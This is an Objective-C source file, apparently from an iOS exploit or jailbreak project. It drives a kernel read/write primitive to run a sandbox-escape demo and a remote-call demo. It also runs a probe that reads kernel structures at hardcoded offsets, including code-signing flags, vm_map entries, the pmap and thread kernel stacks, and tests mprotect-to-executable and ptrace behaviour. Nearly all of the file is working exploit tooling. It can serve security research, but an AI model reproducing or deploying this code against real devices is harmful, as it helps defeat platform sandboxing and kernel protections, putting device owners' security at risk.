#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>

#import <os/log.h>

static void DemoLog(NSString* line) {
    os_log_info(OS_LOG_DEFAULT, "[Demo] %{public}@", line);
    NSLog(@"[Demo] %@", line);
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}


void DemoRunSbxEscape(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBX krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"SBX krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBX RemoteCall layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      DemoLog(@"SBX RemoteCall layout resolved OK");
      NSError* error = nil;
      BOOL passed = krw_duo_sbx_escape(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"SBX RemoteCall retained unsafe state; restoring socket carrier anyway before exit");
          passed = NO;
      }
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBX KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX ESCAPE PASS");
      finish(passed);
    });
}


void DemoRunSbxKrw(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBK krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBK layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* error = nil;
      BOOL passed = krw_duo_patch_sbx_krw(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX KRW ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBK KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX KRW ESCAPE PASS");
      finish(passed);
    });
}

#import <pthread.h>
#import <mach/mach.h>
#import <sys/mman.h>
#import <sys/wait.h>
#import <errno.h>
#import <unistd.h>
#import <stdatomic.h>

extern long ptrace(int request, pid_t pid, void* addr, int data);

#define TXMP1_LOG(fmt, ...) do { \
    NSString* _l = [NSString stringWithFormat:(fmt), ##__VA_ARGS__]; \
    os_log_info(OS_LOG_DEFAULT, "[TXMP1] %{public}@", _l); \
    NSLog(@"[TXMP1] %@", _l); \
    fprintf(stdout, "[TXMP1] %s\n", [_l UTF8String]); fflush(stdout); \
} while (0)

static volatile int gTxmP1Stage = 0;
static volatile uint64_t gTxmP1Port = 0;
static volatile uint64_t gTxmP1Addr = 0;
static volatile int gTxmP1MprotectRet = 0;
static volatile int gTxmP1MprotectErrno = 0;

static void* TxmP1Worker(void* arg) {
    (void)arg;
    mach_port_t mt = pthread_mach_thread_np(pthread_self());
    gTxmP1Port = (uint64_t)mt;
    size_t sz = 0x10000;
    void* p = mmap(NULL, sz, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
    TXMP1_LOG(@"worker mmap ret=%p errno=%d", p, errno);
    if (p != MAP_FAILED) {
        memset(p, 0x41, 16);
        gTxmP1Addr = (uint64_t)p;
    }
    gTxmP1Stage = 1;
    while (gTxmP1Stage == 1) {
        usleep(2000);
    }
    if (gTxmP1Stage == 2 && p != MAP_FAILED) {
        errno = 0;
        int mr = mprotect(p, sz, PROT_READ | PROT_EXEC);
        gTxmP1MprotectRet = mr;
        gTxmP1MprotectErrno = errno;
        TXMP1_LOG(@"worker mprotect(RX) ret=%d errno=%d", mr, gTxmP1MprotectErrno);
        gTxmP1Stage = 3;
    }
    while (gTxmP1Stage != 4) {
        usleep(2000);
    }
    if (p != MAP_FAILED) munmap(p, sz);
    return NULL;
}

static BOOL TxmP1FindEntry(uint64_t map, uint64_t start, uint64_t end, uint64_t* outEntry) {
    // Data-driven search: find a kernel pointer (up to 2 hops from map) to a struct
    // whose +0x10 == vme_start and +0x18 == vme_end.
    uint64_t qmap[40] = {0};
    if (krw_kreadbuf(map, qmap, sizeof(qmap)) != KRWStatusOK) return NO;
    uint64_t cands[160];
    int nc = 0;
    for (int i = 0; i < 40 && nc < 120; i++) {
        uint64_t p = RCDemoPointerForAccess(qmap[i]);
        if (RCDemoKernelPointer(p)) cands[nc++] = p;
    }
    for (int i = 0; i < nc; i++) {
        uint64_t c = cands[i];
        uint64_t buf[12] = {0};
        if (krw_kreadbuf(c, buf, sizeof(buf)) != KRWStatusOK) continue;
        uint64_t v0 = RCDemoPointerForAccess(buf[2]); // +0x10
        uint64_t v1 = RCDemoPointerForAccess(buf[3]); // +0x18
        if (v0 == start && v1 == end) { *outEntry = c; return YES; }
        for (int j = 0; j < 10; j++) {
            uint64_t p2 = RCDemoPointerForAccess(buf[j]);
            if (!RCDemoKernelPointer(p2)) continue;
            uint64_t b2[4] = {0};
            if (krw_kreadbuf(p2, b2, 32) != KRWStatusOK) continue;
            if (RCDemoPointerForAccess(b2[2]) == start && RCDemoPointerForAccess(b2[3]) == end) {
                *outEntry = p2; return YES;
            }
        }
    }
    return NO;
}

void DemoRunTxmProbe1(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      TXMP1_LOG(@"TXMP1 PROBE START (read-only KRW)");
      int st = krw_init(^(NSString* line) { TXMP1_LOG(@"krw: %@", line); });
      if (st != KRWStatusOK) {
          TXMP1_LOG(@"krw_init failed: %@", krw_last_error());
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      TXMP1_LOG(@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase);
      NSString* layoutErr = nil;
      BOOL okLayout = RCDemoResolveTarget(&layoutErr);
      TXMP1_LOG(@"layout resolved=%d err=%@", okLayout, layoutErr ?: @"-");
      if (!okLayout) {
          krw_deinit();
          TXMP1_LOG(@"TXMP1 DONE FAIL krw_deinit after layout fail");
          finish(NO);
          return;
      }
      const RCDemoLayout* lay = RCDemoCurrentLayout();
      uint64_t selfProc = 0, selfTask = 0, dummyT = 0, dummyRO = 0;
      uint32_t ctid = 0;
      BOOL pOk = RCDemoResolveProcByPID(getpid(), &selfProc);
      BOOL tOk = pOk && RCDemoResolveTaskForProc(selfProc, &selfTask, &dummyT, &dummyRO, &ctid);
      TXMP1_LOG(@"selfProc=%#llx (ok=%d) selfTask=%#llx (ok=%d) layTask=%#llx", selfProc, pOk, selfTask, tOk, lay->self_task);

      // Read csflags at proc_ro + 0x24 (verified from proc_getcsflags on 24B156).
      uint64_t procROraw = 0, procRO = 0;
      uint32_t csflags = 0;
      if (krw_kreadbuf(selfProc + 0x18, &procROraw, 8) == KRWStatusOK) {
          procRO = RCDemoPointerForAccess(procROraw);
          if (krw_kreadbuf(procRO + 0x24, &csflags, 4) == KRWStatusOK) {
              TXMP1_LOG(@"proc_ro=%#llx csflags=%#x get-task-allow=%d CS_KILL=%d CS_HARD=%d CS_DEBUGGED=%d",
                        procRO, csflags, !!(csflags & 0x4), !!(csflags & 0x200), !!(csflags & 0x100), !!(csflags & 0x10000000));
          } else TXMP1_LOG(@"failed to read csflags at proc_ro=%#llx+0x24", procRO);
      }

      uint64_t map = 0, pmap = 0, pmapRaw = 0, txmASRaw = 0;
      if (krw_kreadbuf(selfTask + 0x28, &map, 8) == KRWStatusOK) map = RCDemoPointerForAccess(map);
      if (map && krw_kreadbuf(map + 0x58, &pmapRaw, 8) == KRWStatusOK) {
          pmap = RCDemoPointerForAccess(pmapRaw);
          if (pmap && krw_kreadbuf(pmap + 0x88, &txmASRaw, 8) == KRWStatusOK) {
              TXMP1_LOG(@"map=%#llx pmap=%#llx pmap+0x88 raw txm_addr_space=%#llx masked=%#llx",
                        map, pmap, txmASRaw, RCDemoPointerForAccess(txmASRaw));
          } else TXMP1_LOG(@"map=%#llx pmap=%#llx failed read pmap+0x88", map, pmap);
      }

      // Spawn worker thread for stack + mprotect path test.
      gTxmP1Stage = 0; gTxmP1Port = 0; gTxmP1Addr = 0;
      pthread_t wth;
      int pr = pthread_create(&wth, NULL, TxmP1Worker, NULL);
      TXMP1_LOG(@"pthread_create ret=%d", pr);
      for (int i = 0; i < 500 && gTxmP1Stage != 1; i++) usleep(2000);

      uint64_t wThread = 0, kstack = 0, savedSP = 0;
      if (gTxmP1Port) {
          BOOL rok = RCDemoResolvePortKobject(lay->self_task, (mach_port_t)gTxmP1Port, &wThread);
          TXMP1_LOG(@"worker port=%#llx resolved thread=%#llx ok=%d", gTxmP1Port, wThread, rok);
          if (rok && wThread) {
              uint64_t kraw = 0, sraw = 0;
              krw_kreadbuf(wThread + 0x150, &kraw, 8);
              kstack = RCDemoPointerForAccess(kraw);
              krw_kreadbuf(kstack + 0x60, &sraw, 8);
              savedSP = RCDemoPointerForAccess(sraw);
              TXMP1_LOG(@"worker kstack raw=%#llx -> %#llx savedSP=%#llx", kraw, kstack, savedSP);
              int okChunks = 0;
              for (int c = 0; c < 16; c++) {
                  uint64_t tmp[128];
                  if (krw_kreadbuf(kstack + (uint64_t)c * 0x400ULL, tmp, 0x400) == KRWStatusOK) okChunks++;
              }
              TXMP1_LOG(@"kernel stack readable chunks=%d/16", okChunks);
          }
      }

      // Find vm_map_entry before mprotect and after mprotect.
      uint64_t startVA = gTxmP1Addr, endVA = gTxmP1Addr + 0x10000ULL, entry = 0;
      if (map && startVA) {
          if (TxmP1FindEntry(map, startVA, endVA, &entry)) {
              uint64_t eb[10] = {0};
              krw_kreadbuf(entry, eb, sizeof(eb));
              uint32_t w38 = 0;
              krw_kreadbuf(entry + 0x38, &w38, 4);
              TXMP1_LOG(@"entry BEFORE=%#llx prot=%u maxprot=%u jit=%u csm=%u udbg=%u w38=%#x",
                        entry, (w38 >> 4) & 7, (w38 >> 8) & 0xf, (w38 >> 18) & 1, (w38 >> 19) & 1, (w38 >> 23) & 1, w38);
          } else TXMP1_LOG(@"entry BEFORE not found in map=%#llx for [%#llx,%#llx)", map, startVA, endVA);
      }

      // Trigger userland mprotect on worker and record outcome.
      gTxmP1Stage = 2;
      for (int i = 0; i < 2000 && gTxmP1Stage != 3; i++) usleep(2000);
      TXMP1_LOG(@"mprotect done stage=%d ret=%d errno=%d", gTxmP1Stage, gTxmP1MprotectRet, gTxmP1MprotectErrno);

      if (map && startVA) {
          uint64_t entry2 = 0;
          if (TxmP1FindEntry(map, startVA, endVA, &entry2) && entry2) {
              uint32_t w38b = 0;
              krw_kreadbuf(entry2 + 0x38, &w38b, 4);
              TXMP1_LOG(@"entry AFTER=%#llx prot=%u maxprot=%u jit=%u csm=%u udbg=%u w38=%#x",
                        entry2, (w38b >> 4) & 7, (w38b >> 8) & 0xf, (w38b >> 18) & 1, (w38b >> 19) & 1, (w38b >> 23) & 1, w38b);
          }
      }
      // Re-read csflags after mprotect (unchanged expected).
      uint32_t csflags2 = 0;
      if (procRO && krw_kreadbuf(procRO + 0x24, &csflags2, 4) == KRWStatusOK) {
          TXMP1_LOG(@"csflags AFTER mprotect=%#x", csflags2);
      }

      // Optional userland fork/ptrace test (pure syscalls; fork may be denied by sandbox).
      errno = 0;
      int pfds[2] = {-1, -1};
      pipe(pfds);
      pid_t ch = fork();
      if (ch == 0) {
          close(pfds[0]);
          errno = 0;
          long r = ptrace(0 /*PT_TRACE_ME*/, 0, 0, 0);
          int e = errno;
          write(pfds[1], &r, sizeof(r));
          write(pfds[1], &e, sizeof(e));
          close(pfds[1]);
          _exit(0);
      } else if (ch > 0) {
          close(pfds[1]);
          long r = -999; int e = -1;
          ssize_t n1 = read(pfds[0], &r, sizeof(r));
          ssize_t n2 = read(pfds[0], &e, sizeof(e));
          close(pfds[0]);
          int stw = 0; waitpid(ch, &stw, 0);
          TXMP1_LOG(@"child PT_TRACE_ME pipe n1=%ld n2=%ld ret=%ld errno=%d wait_status=%#x", (long)n1, (long)n2, r, e, stw);
          if (procRO) {
              uint32_t csAfter = 0;
              if (krw_kreadbuf(procRO + 0x24, &csAfter, 4) == KRWStatusOK) {
                  TXMP1_LOG(@"parent csflags after child PT_TRACE_ME=%#x (CS_DEBUGGED=%d)", csAfter, !!(csAfter & 0x10000000));
              }
          }
      } else {
          close(pfds[0]); close(pfds[1]);
          TXMP1_LOG(@"fork failed errno=%d (expected EPERM under sandbox)", errno);
      }

      gTxmP1Stage = 4;
      pthread_join(wth, NULL);

      int ds = krw_deinit();
      TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d PASS (probe finished)", ds);
      finish(ds == KRWStatusOK);
    });
}
